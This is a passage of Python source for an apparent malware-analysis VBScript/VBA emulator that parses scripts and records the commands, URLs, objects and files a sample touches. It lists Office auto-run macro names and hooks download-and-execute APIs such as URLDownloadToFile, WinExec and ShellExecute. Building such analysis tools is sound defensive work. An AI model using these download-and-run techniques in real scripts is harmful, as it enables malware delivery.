            self.skip_nl()
            t = self.terminator()
            if t == "case":
                self.adv()
                if self.kw() == "else":
                    self.adv()
                    else_body = self.parse_block({"case", "end:select"})
                    continue
                conds = []
                while True:
                    if self.kw() == "is":
                        self.adv()
                        o = self._binop_at()
                        if o is None:
                            raise _VbParseError("Case Is operator expected")
                        self.adv()
                        conds.append(("is", o, self.parse_expr()))
                    else:
                        a = self.parse_expr()
                        if self.kw() == "to":
                            self.adv()
                            conds.append(("range", a, self.parse_expr()))
                        else:
                            conds.append(("val", a))
                    if self.op() == ",":
                        self.adv()
                        continue
                    break
                cases.append((conds, self.parse_block({"case", "end:select"})))
            elif t == "end:select":
                self.adv()
                self.adv()
                break
            elif self.peek()[0] == "eof" or t is not None:
                break
            else:
                self.skip_line()
        return ("select", ln, subject, cases, else_body)

    def _params(self) -> list[tuple]:
        params: list[tuple] = []
        if self.op() != "(":
            return params
        self.adv()
        while self.op() != ")":
            byref, optional, paramarray, default = True, False, False, None
            while self.kw() in ("byval", "byref", "optional", "paramarray"):
                k = self.kw()
                self.adv()
                if k == "byval":
                    byref = False
                elif k == "optional":
                    optional = True
                elif k == "paramarray":
                    paramarray = True
            name = self.ident()
            if self.op() == "(":
                self.adv()
                self.expect_op(")")
            if self.kw() == "as":
                self.adv()
                self.dotted()
            if self.op() == "=":
                self.adv()
                default = self.parse_expr()
            params.append((name, byref, optional, default, paramarray))
            if self.op() == ",":
                self.adv()
                continue
            break
        self.expect_op(")")
        return params

    def _proc(self, ln: int, kind: str) -> tuple:
        self.adv()
        if kind == "property":
            if self.kw() in ("get", "let", "set"):
                self.adv()
        name = self.ident()
        params = self._params()
        if self.kw() == "as":
            self.adv()
            self.dotted()
            if self.op() == "(":
                self.adv()
                self.expect_op(")")
        while not self.eos():
            self.adv()
        body = self.parse_block({"end:" + kind})
        if self.terminator() == "end:" + kind:
            self.adv()
            self.adv()
        return ("proc", ln, _VbProc(name, params, body, kind != "sub"))

    def st_sub(self, ln: int) -> tuple:
        return self._proc(ln, "sub")

    def st_function(self, ln: int) -> tuple:
        return self._proc(ln, "function")

    def st_property(self, ln: int) -> tuple:
        return self._proc(ln, "property")

    def _skip_until_end(self, word: str) -> None:
        while self.peek()[0] != "eof":
            if self.peek(-1)[0] == "nl" and self.kw() == "end" and self.kw(1) == word:
                self.adv()
                self.adv()
                return
            self.adv()

    def st_class(self, ln: int) -> tuple:
        self._skip_until_end("class")
        return ("skip", ln, "Class definitions are not emulated")

    def st_type(self, ln: int) -> tuple:
        if self.op(1) in ("=", "(", "."):
            return self.parse_exprstmt(ln)
        self._skip_until_end("type")
        return ("nop", ln)

    def st_enum(self, ln: int) -> tuple:
        self._skip_until_end("enum")
        return ("nop", ln)

    def st_with(self, ln: int) -> tuple:
        self.adv()
        e = self.parse_expr()
        body = self.parse_block({"end:with"})
        if self.terminator() == "end:with":
            self.adv()
            self.adv()
        return ("with", ln, e, body)

    def st_exit(self, ln: int) -> tuple:
        self.adv()
        what = self.kw() or ""
        self.adv()
        return ("exit", ln, what)

    def st_on(self, ln: int) -> tuple:
        start = self.i
        self.adv()
        if self.kw() != "error":
            raise _VbParseError("On ... not supported")
        while not self.eos():
            self.adv()
        return ("onerror", ln, self.line_text(start))

    def st_call(self, ln: int) -> tuple:
        self.adv()
        target, _, _ = self.parse_postfix()
        if target[0] == "index":
            return ("call", ln, target[1], target[2])
        return ("call", ln, target, [])

    def _nop(self, ln: int) -> tuple:
        while not self.eos():
            self.adv()
        return ("nop", ln)

    st_option = st_randomize = st_goto = st_resume = st_stop = st_attribute = _nop
    st_implements = st_event = st_lset = st_rset = st_defint = st_defstr = st_deflng = _nop

    def st_erase(self, ln: int) -> tuple:
        self.adv()
        names = [self.ident()]
        while self.op() == ",":
            self.adv()
            names.append(self.ident())
        return ("erase", ln, names)

    def st_declare(self, ln: int) -> tuple:
        self.adv()
        if self.kw() == "ptrsafe":
            self.adv()
        if self.kw() in ("function", "sub"):
            self.adv()
        name = self.ident()
        lib = alias = ""
        if self.kw() == "lib":
            self.adv()
            if self.peek()[0] == "str":
                lib = self.adv()[1][1:-1]
        if self.kw() == "alias":
            self.adv()
            if self.peek()[0] == "str":
                alias = self.adv()[1][1:-1]
        while not self.eos():
            self.adv()
        return ("declare", ln, name, lib, alias)

    def st_end(self, ln: int) -> tuple:
        self.adv()
        return ("end", ln)

    def _handle(self) -> tuple:
        if self.op() == "#":
            self.adv()
        return self.parse_operand()

    def st_open(self, ln: int) -> tuple:
        if self.op(1) in ("=", "(", "."):
            return self.parse_exprstmt(ln)
        self.adv()
        path = self.parse_expr()
        self.expect_kw("for")
        mode = self.kw() or "output"
        while not self.eos() and self.kw() != "as":
            self.adv()
        self.expect_kw("as")
        h = self._handle()
        while not self.eos():
            self.adv()
        return ("fopen", ln, path, mode, h)

    def st_print(self, ln: int) -> tuple:
        if self.op(1) != "#":
            return self.parse_exprstmt(ln)
        self.adv()
        h = self._handle()
        exprs = []
        while self.op() in (",", ";"):
            self.adv()
            if self.eos():
                break
            exprs.append(self.parse_expr())
        return ("fprint", ln, h, exprs, True)

    def st_write(self, ln: int) -> tuple:
        return self.st_print(ln)

    def st_put(self, ln: int) -> tuple:
        if self.op(1) != "#":
            return self.parse_exprstmt(ln)
        self.adv()
        h = self._handle()
        self.expect_op(",")
        if self.op() != ",":
            self.parse_expr()
        self.expect_op(",")
        return ("fprint", ln, h, [self.parse_expr()], False)

    def st_close(self, ln: int) -> tuple:
        if not (self.peek(1)[0] in ("nl", "eof") or self.op(1) == "#"):
            return self.parse_exprstmt(ln)
        self.adv()
        h = None
        if not self.eos():
            h = self._handle()
            while not self.eos():
                self.adv()
        return ("fclose", ln, h)

    def parse_exprstmt(self, ln: int) -> tuple:
        target, lp, before = self.parse_postfix()
        if self.op() == "=":
            self.adv()
            return ("assign", ln, target, self.parse_expr())
        if self.eos() or self.kw() == "else":
            if target[0] == "index":
                return ("call", ln, target[1], target[2])
            return ("call", ln, target, [])
        if lp is not None and before is not None:
            self.i = lp
            target = before
        if target[0] not in ("id", "member", "wmember"):
            raise _VbParseError("not a callable statement")
        return ("call", ln, target, self.parse_args_noparen())

    def parse_args_noparen(self) -> list:
        args: list = []
        if self.eos() or self.kw() == "else":
            return args
        while True:
            if self.op() == ",":
                args.append(_VB_MISSING_NODE)
            else:
                if self.peek()[0] == "id" and self.op(1) == ":=":
                    self.adv()
                    self.adv()
                args.append(self.parse_expr())
            if self.op() == ",":
                self.adv()
                if self.eos():
                    args.append(_VB_MISSING_NODE)
                    break
                continue
            break
        return args

    def parse_args_paren(self) -> list:
        args: list = []
        if self.op() == ")":
            self.adv()
            return args
        while True:
            if self.op() in (",", ")"):
                args.append(_VB_MISSING_NODE)
            else:
                if self.peek()[0] == "id" and self.op(1) == ":=":
                    self.adv()
                    self.adv()
                args.append(self.parse_expr())
            if self.op() == ",":
                self.adv()
                continue
            break
        self.expect_op(")")
        return args

    def parse_postfix(self) -> tuple[tuple, int | None, tuple | None]:
        tp, v, _ = self.peek()
        if self.op() in (".", " ."):
            self.adv()
            expr: tuple = ("wmember", self.ident())
        elif tp == "id":
            self.adv()
            expr = ("id", _vb_name(v))
        else:
            raise _VbParseError(f"unexpected '{v}'")
        lp: int | None = None
        before: tuple | None = None
        while True:
            if self.op() == "(":
                lp, before = self.i, expr
                self.adv()
                expr = ("index", expr, self.parse_args_paren())
            elif self.op() in (".", "!") and self.peek(1)[0] == "id":
                self.adv()
                expr = ("member", expr, _vb_name(self.adv()[1]))
                lp = before = None
            else:
                break
        return expr, lp, before

    # -- expressions
    def parse_expr(self) -> tuple:
        return self._p(0)

    def _binop_at(self) -> str | None:
        tp, v, _ = self.peek()
        if tp == "op":
            return {"=<": "<=", "=>": ">=", "><": "<>"}.get(v, v)
        if tp == "id" and v.lower() in _VB_WORD_OPS:
            return v.lower()
        return None

    def _p(self, lvl: int) -> tuple:
        spec = _VB_BIN_LEVELS[lvl]
        if spec == "NOT":
            if self.kw() == "not":
                self.adv()
                return ("not", self._p(lvl))
            return self._p(lvl + 1)
        if spec == "NEG":
            if self.op() == "-":
                self.adv()
                return ("neg", self._p(lvl))
            if self.op() == "+":
                self.adv()
                return self._p(lvl)
            return self._p(lvl + 1)
        if spec == "POW":
            left = self.parse_operand()
            ops, xs = [], [left]
            while self.op() == "^":
                self.adv()
                ops.append("^")
                xs.append(self._pow_rhs())
            return left if not ops else ("bin", ops, xs)
        left = self._p(lvl + 1)
        ops, xs = [], [left]
        while True:
            o = self._binop_at()
            if o not in spec:
                break
            self.adv()
            ops.append(o)
            xs.append(self._p(lvl + 1))
        return left if not ops else ("bin", ops, xs)

    def _pow_rhs(self) -> tuple:
        if self.op() == "-":
            self.adv()
            return ("neg", self._pow_rhs())
        if self.op() == "+":
            self.adv()
            return self._pow_rhs()
        return self.parse_operand()

    def parse_operand(self) -> tuple:
        tp, v, _ = self.peek()
        if tp == "num":
            self.adv()
            s = v.rstrip("%!#@")
            if re.fullmatch(r"\d+", s):
                return ("lit", int(s))
            return ("lit", float(s))
        if tp in ("hex", "oct"):
            self.adv()
            digits = v[2:].rstrip("&")
            n = int(digits, 16 if tp == "hex" else 8)
            if not v.endswith("&") and n >= 0x8000 and n <= 0xFFFF and (len(digits) <= 4 if tp == "hex" else n <= 0xFFFF):
                n -= 0x10000
            elif 0x80000000 <= n <= 0xFFFFFFFF:
                n -= 1 << 32
            return ("lit", n)
        if tp == "str":
            self.adv()
            return ("lit", v[1:-1].replace('""', '"'))
        if tp == "date":
            self.adv()
            return ("lit", v[1:-1])
        if tp == "op" and v == "(":
            self.adv()
            e = self.parse_expr()
            self.expect_op(")")
            return e
        if tp == "op" and v in (".", " ."):
            return self.parse_postfix()[0]
        if tp == "id":
            k = v.lower()
            if k == "true":
                self.adv()
                return ("lit", True)
            if k == "false":
                self.adv()
                return ("lit", False)
            if k == "empty":
                self.adv()
                return ("lit", None)
            if k == "null":
                self.adv()
                return ("null",)
            if k == "nothing":
                self.adv()
                return ("nothing",)
            if k == "new":
                self.adv()
                return ("new", self.dotted())
            if k == "not":
                self.adv()
                return ("not", self.parse_operand())
            return self.parse_postfix()[0]
        if tp == "op" and v == "-":
            self.adv()
            return ("neg", self.parse_operand())
        raise _VbParseError(f"unexpected '{v}'")


# --- interpreter -----------------------------------------------------------------

_VB_CONSTS: dict[str, Any] = {
    "vbcrlf": "\r\n", "vbnewline": "\r\n", "vbcr": "\r", "vblf": "\n", "vbtab": "\t",
    "vbnullstring": "", "vbnullchar": "\x00", "vbback": "\x08", "vbformfeed": "\x0c", "vbverticaltab": "\x0b",
    "vbtrue": -1, "vbfalse": 0, "vbusedefault": -2, "vbhide": 0, "vbnormalfocus": 1, "vbminimizedfocus": 2,
    "vbmaximizedfocus": 3, "vbnormalnofocus": 4, "vbminimizednofocus": 6, "vbbinarycompare": 0,
    "vbtextcompare": 1, "vbobjecterror": -2147221504, "vbokonly": 0, "vbokcancel": 1, "vbyesno": 4,
    "vbcritical": 16, "vbquestion": 32, "vbexclamation": 48, "vbinformation": 64, "vbok": 1, "vbyes": 6,
    "vbno": 7, "vbcancel": 2, "vbempty": 0, "vbnull": 1, "vbinteger": 2, "vblong": 3, "vbsingle": 4,
    "vbdouble": 5, "vbstring": 8, "vbobject": 9, "vbboolean": 11, "vbvariant": 12, "vbbyte": 17,
    "vbarray": 8192, "vbuppercase": 1, "vblowercase": 2, "vbpropercase": 3, "vbunicode": 64,
    "vbfromunicode": 128, "vbmethod": 1, "vbget": 2, "vblet": 4, "vbset": 8, "vbsunday": 1,
    "vbgeneraldate": 0, "vblongdate": 1, "vbshortdate": 2, "vblongtime": 3, "vbshorttime": 4,
    "adtypebinary": 1, "adtypetext": 2, "adsavecreateoverwrite": 2, "adsavecreatenotexist": 1,
    "forreading": 1, "forwriting": 2, "forappending": 8,
}

_VB_AUTOEXEC = ("autoopen", "document_open", "workbook_open", "auto_open", "autoexec",
                "autonew", "document_new", "workbook_activate", "auto_close", "autoclose",
                "document_close", "workbook_beforeclose")
_VB_EVENT_RE = re.compile(r"_(open|activate|layout|painted|initialize|resize|gotfocus|change|click|"
                          r"close|beforeclose|contentcontrolonenter|mousemove|mouseenter)$")


class _VbInterp:
    """Tree-walking VBScript interpreter with mock objects and capture lists."""

    def __init__(self, timeout_s: float, max_steps: int, vba: bool = False, host: str | None = None,
                 env: dict | None = None) -> None:
        env = env or {}
        #: environment model (item 18): variables, date, Office version, locale
        self.env: dict[str, str] = {**EMU_FAKE_ENV, **{str(k).upper(): str(v) for k, v in
                                                       (env.get("vars") or {}).items()}}
        self.env_date: tuple[int, int, int] = tuple(env.get("date") or _VB_DEFAULT_DATE)  # type: ignore[assignment]
        self.office_version = str(env.get("office") or "16.0")
        self.lcid = int(env.get("lcid") or 1033)
        self.env_reads: set[str] = set()
        self.deadline = time.monotonic() + timeout_s
        self.max_steps = max_steps
        self.steps = 0
        self.vba = vba
        self.g: dict[str, Any] = {}
        self.frames: list[dict[str, Any]] = []
        self.frame_names: list[str] = []
        self.with_stack: list[Any] = []
        self.procs: dict[str, _VbProc] = {}
        self.declared: dict[str, tuple[str, str]] = {}
        self.evals: list[str] = []
        self.runs: list[str] = []
        self.urls: list[str] = []
        self.objects: list[str] = []
        self._objseen: set[str] = set()
        self.output: list[str] = []
        self.warnings: list[str] = []
        self.files: dict[str, tuple[str, bytes]] = {}
        self.handles: dict[int, str] = {}
        self.temp_counter = 0x4242
        self.exec_depth = 0
        self.rnd_state = 0x50000
        self.rnd_last = 0.0
        #: virtual clock (seconds slept via WScript.Sleep etc.) so Timer/Now-based
        #: sleep-skipping checks see the time pass that a real host would
        self.vclock = 0.0
        self.g["wscript"] = _VbWScript(self)
        self.g["wsh"] = self.g["wscript"]
        self.g["err"] = _VbErr(self)
        self.g["debug"] = _VbDebug(self)
        if vba:
            self.g["application"] = _VbApplication(self)
            for n in ("activedocument", "thisdocument", "activeworkbook", "thisworkbook", "activesheet",
                      "selection", "documents", "workbooks", "sheets", "worksheets", "range", "cells",
                      "activepresentation", "userform1", "me", "vba", "system", "options", "excel4macrosheets"):
                self.g[n] = _VbGeneric(self, n)
        if host == "hta":
            for n in ("window", "document", "navigator", "location", "self", "external", "screen"):
                self.g[n] = _VbGeneric(self, n)

    # -- environment reads (recorded so env-keyed retries know what to vary)
    def env_get(self, name: str) -> str:
        key = str(name).upper()
        self.env_reads.add("env:" + key)
        return self.env.get(key, "")

    def env_dt(self) -> _vb_datetime.date:
        self.env_reads.add("date")
        with contextlib.suppress(ValueError, TypeError):
            return _vb_datetime.date(*self.env_date)
        return _vb_datetime.date(*_VB_DEFAULT_DATE)

    # -- virtual clock
    def sleep_ms(self, ms: Any) -> None:
        """Advance the virtual clock (never really sleeps)."""
        with contextlib.suppress(Exception):
            self.vclock += max(0.0, min(float(_vb_num(ms)), 86_400_000.0)) / 1000.0

    def now_seconds(self) -> float:
        """Seconds since midnight on the virtual clock (starts at noon; +1 ms per 1000 steps)."""
        return (43200.0 + self.vclock + self.steps / 1_000_000.0) % 86400.0

    # -- capture helpers
    def log_obj(self, s: str) -> None:
        s = s[:600]
        if s not in self._objseen and len(self.objects) < _EMU_MAX_CAPTURE:
            self._objseen.add(s)
            self.objects.append(s)

    def add_run(self, cmd: str) -> None:
        if len(self.runs) < _EMU_MAX_CAPTURE:
            self.runs.append(cmd[:1048576])

    def add_url(self, url: str) -> None:
        if url and len(self.urls) < _EMU_MAX_CAPTURE:
            self.urls.append(url.strip()[:2048])

    def warn(self, msg: str) -> None:
        if len(self.warnings) < 300:
            self.warnings.append(msg[:300])

    def fs_write(self, path: str, data: bytes, append: bool) -> None:
        key = path.replace("/", "\\").lower()
        old = self.files.get(key)
        cur = old[1] if (append and old) else b""
        new = cur + data
        if len(new) > LIMITS["max_layer_bytes"]:
            new = new[: LIMITS["max_layer_bytes"]]
        self.files[key] = (old[0] if old else path, new)

    def fs_read(self, path: str) -> bytes | None:
        key = path.replace("/", "\\").lower()
        v = self.files.get(key)
        if v is None and key == (EMU_SCRIPT_DIR + "\\sample.vbs").lower():
            # the script reading itself (WScript.ScriptFullName): serve its own source
            src = getattr(self, "self_source", None)
            return src.encode("utf-8", "replace") if isinstance(src, str) else None
        return v[1] if v else None

    def create_object(self, progid: str) -> _VbObj:
        p = progid.strip().lower()
        self.log_obj(f"CreateObject {progid}")
        if p == "wscript.shell" or p.endswith("wshshell"):
            return _VbShell(self)
        if "filesystemobject" in p:
            return _VbFso(self)
        if p in ("adodb.stream", "stream") or p.endswith(".stream"):
            return _VbStream(self)
        if "xmlhttp" in p or "winhttp" in p:
            return _VbHttp(self, progid)
        if p == "shell.application" or p == "shell32.shell":
            return _VbShellApp(self)
        if "dictionary" in p:
            return _VbDict(self)
        if "domdocument" in p or "xmldom" in p:
            return _VbDom(self)
        if "regexp" in p:
            return _VbRegExp(self)
        if p == "collection":
            return _VbCollection(self)
        if p == "wbemscripting.swbemlocator":
            return _VbLocator(self)
        if p == "wscript.network":
            g = _VbGeneric(self, "WScript.Network")
            g.props.update({"username": self.env_get("USERNAME"), "computername": self.env_get("COMPUTERNAME"),
                            "userdomain": self.env_get("USERDOMAIN")})
            return g
        return _VbGeneric(self, progid or "Object")

    def get_object(self, name: str) -> _VbObj:
        self.log_obj(f"GetObject {name}")
        if name.lower().startswith("winmgmts"):
            if re.search(r"(?i)win32_process\s*$", name):
                return _VbWmiProcess(self)
            return _VbWmi(self)
        if re.match(r"(?i)^script(let)?:", name):
            self.add_url(re.sub(r"(?i)^script(let)?:", "", name))
        return _VbGeneric(self, f"GetObject({name})")

    # -- budget
    def tick(self) -> None:
        self.steps += 1
        if self.steps > self.max_steps:
            raise _VbFatal(f"step budget exhausted ({self.max_steps} steps)")
        if not self.steps & 1023 and time.monotonic() > self.deadline:
            raise _VbFatal("timeout")

    # -- scope
    def lookup(self, name: str) -> tuple[bool, Any]:
        if self.frames and name in self.frames[-1]:
            return True, self.frames[-1][name]
        if name in self.g:
            return True, self.g[name]
        if name in _VB_CONSTS:
            return True, _VB_CONSTS[name]
        return False, None

    def assign(self, name: str, value: Any) -> None:
        if self.frames and name in self.frames[-1]:
            self.frames[-1][name] = value
        elif name in self.g or not self.frames:
            self.g[name] = value
        else:
            self.frames[-1][name] = value

    # -- program execution
    def parse(self, code: str) -> list:
        toks = _vb_tokenize(code)
        prog = _VbParser(toks).parse_program()
        for st in prog:
            if st[0] == "skip":
                self.warn(f"line {st[1]}: skipped: {st[2]}")
        return prog

    def hoist(self, prog: list) -> list:
        rest = []
        for st in prog:
            if st[0] == "proc":
                self.procs[st[2].name] = st[2]
            elif st[0] == "declare":
                self.declared[st[2]] = (st[3], st[4])
            else:
                rest.append(st)
        return rest

    def exec_block(self, stmts: list) -> None:
        for st in stmts:
            self.tick()
            try:
                self.exec_stmt(st)
            except (_VbExit, _VbQuit, _VbFatal):
                raise
            except RecursionError:
                self.warn(f"line {st[1]}: recursion too deep")
            except Exception as exc:  # noqa: BLE001 - runtime errors skip the statement
                if len(self.warnings) >= 300:
                    raise _VbFatal("too many runtime errors") from exc
                self.warn(f"line {st[1]}: {type(exc).__name__}: {exc}")
                err = self.g.get("err")
                if isinstance(err, _VbErr):
                    err.props.update({"number": 13, "description": str(exc)[:200]})

    def exec_stmt(self, st: tuple) -> None:
        tag = st[0]
        if tag == "call":
            self.exec_call(st[2], st[3])
        elif tag == "assign":
            self.exec_assign(st[2], self.ev(st[3]))
        elif tag == "if":
            for cond, body in st[2]:
                if _vb_bool(self.ev(cond)):
                    self.exec_block(body)
                    return
            self.exec_block(st[3])
        elif tag == "for":
            self.exec_for(st)
        elif tag == "foreach":
            for item in self.iterate(self.ev(st[3])):
                self.tick()
                self.assign(st[2], item)
                try:
                    self.exec_block(st[4])
                except _VbExit as e:
                    if e.kind == "for":
                        break
                    raise
        elif tag == "do":
            self.exec_do(st)
        elif tag == "select":
            self.exec_select(st)
        elif tag == "dim":
            self.exec_dim(st[2])
        elif tag == "redim":
            for name, dims in st[3]:
                d = [_vb_int(self.ev(x)) for x in dims]
                found, cur = self.lookup(name)
                if st[2] and found and isinstance(cur, _VbArray):
                    cur.redim(d, True)
                else:
                    self.assign(name, _VbArray(d))
        elif tag == "const":
            for name, e in st[2]:
                self.assign(name, self.ev(e))
        elif tag == "with":
            self.with_stack.append(self.ev(st[2]))
            try:
                self.exec_block(st[3])
            finally:
                self.with_stack.pop()
        elif tag == "exit":
            raise _VbExit(st[2])
        elif tag == "end":
            raise _VbQuit()
        elif tag == "proc":
            self.procs[st[2].name] = st[2]
        elif tag == "declare":
            self.declared[st[2]] = (st[3], st[4])
        elif tag == "erase":
            for n in st[2]:
                found, cur = self.lookup(n)
                if found and isinstance(cur, _VbArray):
                    cur.redim(cur.dims, False)
        elif tag == "fopen":
            path = _vb_str(self.ev(st[2]))
            self.handles[_vb_int(self.ev(st[4]))] = path
            self.log_obj(f"Open {path} For {st[3]}")
            if st[3] in ("output", "binary"):
                self.fs_write(path, b"", False)
        elif tag == "fprint":
            path = self.handles.get(_vb_int(self.ev(st[2])))
            if path is None:
                raise _VbError("Bad file name or number")
            vals = [self.ev(e) for e in st[3]]
            data = b"".join(_vb_to_bytes(v) if isinstance(v, (bytes, bytearray, _VbArray)) else
                            _vb_str(v).encode("latin-1", "replace") for v in vals)
            self.fs_write(path, data + (b"\r\n" if st[4] else b""), True)
        elif tag == "fclose":
            if st[2] is None:
                self.handles.clear()
            else:
                self.handles.pop(_vb_int(self.ev(st[2])), None)
        elif tag == "skip":
            return
        # "nop", "onerror": nothing to do (errors are always resumed)

    def exec_for(self, st: tuple) -> None:
        _, _, var, s, e, stp, body = st
        start, end = _vb_num(self.ev(s)), _vb_num(self.ev(e))
        step = _vb_num(self.ev(stp)) if stp is not None else 1
        if step == 0:
            raise _VbError("For step 0")
        self.assign(var, start)
        v = start
        while (step > 0 and v <= end) or (step < 0 and v >= end):
            self.tick()
            try:
                self.exec_block(body)
            except _VbExit as ex:
                if ex.kind == "for":
                    return
                raise
            _, cur = self.lookup(var)
            v = _vb_num(cur) + step
            self.assign(var, v)

    def exec_do(self, st: tuple) -> None:
        _, _, pk, pc, qk, qc, body = st
        while True:
            self.tick()
            if pk:
                c = _vb_bool(self.ev(pc))
                if (pk == "while" and not c) or (pk == "until" and c):
                    return
            try:
                self.exec_block(body)
            except _VbExit as ex:
                if ex.kind in ("do", "while"):
                    return
                raise
            if qk:
                c = _vb_bool(self.ev(qc))
                if (qk == "while" and not c) or (qk == "until" and c):
                    return

    def exec_select(self, st: tuple) -> None:
        v = self.ev(st[2])
        for conds, body in st[3]:
            for c in conds:
                if c[0] == "val":
                    hit = _vb_compare(v, self.ev(c[1])) == 0
                elif c[0] == "range":
                    hit = _vb_compare(v, self.ev(c[1])) >= 0 and _vb_compare(v, self.ev(c[2])) <= 0
                else:
                    hit = _vb_bool(self.binop(c[1], v, self.ev(c[2])))
                if hit:
                    self.exec_block(body)
                    return
        if st[4] is not None:
            self.exec_block(st[4])

    def exec_dim(self, items: list) -> None:
        scope = self.frames[-1] if self.frames else self.g
        for name, dims, newcls in items:
            if dims is not None:
                scope[name] = _VbArray([_vb_int(self.ev(d)) for d in dims]) if dims else _VbArray([-1])
            elif newcls:
                scope[name] = self.new_object(newcls)
            elif name not in scope:
                scope[name] = None

    def new_object(self, cls: str) -> _VbObj:
        c = cls.lower()
        if c.endswith("regexp"):
            return _VbRegExp(self)
        if c.endswith("collection"):
            return _VbCollection(self)
        return self.create_object(cls)

    def iterate(self, coll: Any) -> list:
        if isinstance(coll, _VbArray):
            return coll.flat()
        if isinstance(coll, _VbObj):
            return coll.vb_iter()
        if isinstance(coll, (bytes, bytearray)):
            return list(coll)
        raise _VbError("Object not a collection")

    # -- calls
    def exec_call(self, target: tuple, argx: list) -> None:
        kind = target[0]
        if kind == "id":
            v = self.call_name(target[1], argx)
            if not argx and isinstance(v, _VbFuncRef):
                v.vb_default([])
        elif kind in ("member", "wmember"):
            obj = self.with_obj() if kind == "wmember" else self.ev(target[1])
            self.member_call(obj, target[-1], self.ev_args(argx))
        elif kind == "index":
            self.apply_value(self.ev(target), self.ev_args(argx))
        else:
            self.ev(target)

    def with_obj(self) -> Any:
        if not self.with_stack:
            raise _VbError("Invalid use of '.' outside With")
        return self.with_stack[-1]

    def ev_args(self, argx: list) -> list:
        return [None if a is _VB_MISSING_NODE or a == _VB_MISSING_NODE else self.ev(a) for a in argx]

    def call_name(self, name: str, argx: list) -> Any:
        found, v = self.lookup(name)
        if found:
            if argx and name in self.procs and not isinstance(v, (_VbArray, _VbObj)):
                return self.call_proc(self.procs[name], argx)
            if argx:
                return self.apply_value(v, self.ev_args(argx))
            return v
        proc = self.procs.get(name)
        if proc is not None:
            return self.call_proc(proc, argx)
        bi = _VB_BUILTINS.get(name)
        if bi is not None:
            self.tick()
            return bi(self, self.ev_args(argx))
        if name in self.declared:
            return self.call_declared(name, self.ev_args(argx))
        if argx:
            self.warn(f"unknown function {name}()")
            self.ev_args(argx)
        return None

    def call_declared(self, name: str, args: list) -> Any:
        lib, alias = self.declared[name]
        api = (alias or name).lower()
        sargs = [_vb_safe_repr(a) for a in args]
        self.log_obj(f"API {lib}!{alias or name}({', '.join(sargs)})")
        if "urldownloadtofile" in api and len(args) >= 3:
            self.add_url(_vb_str(args[1]))
            self.log_obj(f"URLDownloadToFile {_vb_str(args[1])} -> {_vb_str(args[2])}")
        elif api in ("winexec",) and args:
            self.add_run(_vb_str(args[0]))
        elif api.startswith("shellexecute") and len(args) >= 3:
            self.add_run(f"{_vb_str(args[2])} {_vb_str(args[3]) if len(args) > 3 else ''}".strip())
        elif api.startswith("createprocess") and len(args) >= 2:
            self.add_run(_vb_str(args[1]) or _vb_str(args[0]))
        return 0

    def call_proc(self, proc: _VbProc, argx: list) -> Any:
        vals = [None if a == _VB_MISSING_NODE else self.ev(a) for a in argx]
        refs: list[str | None] = []
        for a in argx:
            if a != _VB_MISSING_NODE and a[0] == "id":
                found, v = self.lookup(a[1])
                refs.append(a[1] if found and a[1] not in _VB_CONSTS and not isinstance(v, _VbObj) else None)
            else:
                refs.append(None)
        return self.call_proc_values(proc, vals, refs)

    def call_proc_values(self, proc: _VbProc, vals: list, refs: list | None = None) -> Any:
        if len(self.frames) >= 60:
            raise _VbError("recursion cap reached (60 nested calls)")
        frame: dict[str, Any] = {}
        for i, (pname, _byref, _opt, default, paramarray) in enumerate(proc.params):
            if paramarray:
                frame[pname] = _VbArray(items=list(vals[i:]))
                break
            if i < len(vals) and vals[i] is not None:
                frame[pname] = vals[i]
            else:
                frame[pname] = self.ev(default) if default is not None else (vals[i] if i < len(vals) else None)
        if proc.is_func:
            frame.setdefault(proc.name, None)
        self.frames.append(frame)
        self.frame_names.append(proc.name)
        try:
            self.exec_block(proc.body)
        except _VbExit as e:
            if e.kind not in ("sub", "function", "property"):
                self.warn(f"Exit {e.kind} outside loop in {proc.name}")
        finally:
            self.frames.pop()
            self.frame_names.pop()
        if refs:
            for i, (pname, byref, _o, _d, pa) in enumerate(proc.params):
                if pa or i >= len(refs):
                    break
                if byref and refs[i]:
                    self.assign(refs[i], frame.get(pname))
        return frame.get(proc.name) if proc.is_func else None

    def apply_value(self, v: Any, args: list) -> Any:
        if isinstance(v, _VbArray):
            return v.get(args)
        if isinstance(v, _VbObj):
            return v.vb_default(args)
        if isinstance(v, (bytes, bytearray)) and len(args) == 1:
            return bytes(v)[_vb_int(args[0])]
        raise _VbError("Type mismatch (not an array or function)")

    def member_call(self, obj: Any, name: str, args: list) -> Any:
        self.tick()
        if isinstance(obj, _VbObj):
            return obj.vb_call(name, args)
        if obj is VB_NOTHING or obj is None:
            raise _VbError(f"Object required: '.{name}'")
        raise _VbError(f"Object required (.{name} on {type(obj).__name__})")

    def exec_assign(self, target: tuple, value: Any) -> None:
        kind = target[0]
        if kind == "id":
            self.assign(target[1], value)
        elif kind == "index":
            base, argx = target[1], target[2]
            args = self.ev_args(argx)
            if base[0] == "id":
                found, cur = self.lookup(base[1])
                if isinstance(cur, _VbArray):
                    cur.set(args, value)
                elif isinstance(cur, _VbObj):
                    cur.vb_set_default(args, value)
                else:
                    raise _VbError(f"cannot assign to {base[1]}(...)")
            elif base[0] in ("member", "wmember"):
                obj = self.with_obj() if base[0] == "wmember" else self.ev(base[1])
                if not isinstance(obj, _VbObj):
                    raise _VbError("Object required")
                cur = obj.vb_call(base[-1], []) if base[-1] in obj.props else None
                if isinstance(cur, _VbArray):
                    cur.set(args, value)
                else:
                    obj.vb_let(base[-1], value, args)
            else:
                raise _VbError("invalid assignment target")
        elif kind in ("member", "wmember"):
            obj = self.with_obj() if kind == "wmember" else self.ev(target[1])
            if not isinstance(obj, _VbObj):
                raise _VbError("Object required")
            obj.vb_let(target[-1], value, [])
        else:
            raise _VbError("invalid assignment target")

    # -- expressions
    def ev(self, node: tuple) -> Any:
        tag = node[0]
        if tag == "lit":
            return node[1]
        if tag == "id":
            return self.call_name(node[1], [])
        if tag == "bin":
            ops, xs = node[1], node[2]
            v = self.ev(xs[0])
            for o, x in zip(ops, xs[1:], strict=True):
                v = self.binop(o, v, self.ev(x))
            return v
        if tag == "index":
            base, argx = node[1], node[2]
            if base[0] == "id":
                return self.call_name(base[1], argx)
            if base[0] in ("member", "wmember"):
                obj = self.with_obj() if base[0] == "wmember" else self.ev(base[1])
                return self.member_call(obj, base[-1], self.ev_args(argx))
            return self.apply_value(self.ev(base), self.ev_args(argx))
        if tag == "member":
            return self.member_call(self.ev(node[1]), node[2], [])
        if tag == "wmember":
            return self.member_call(self.with_obj(), node[1], [])
        if tag == "not":
            v = self.ev(node[1])
            if isinstance(v, bool):
                return not v
            if v is VB_NULL:
                return VB_NULL
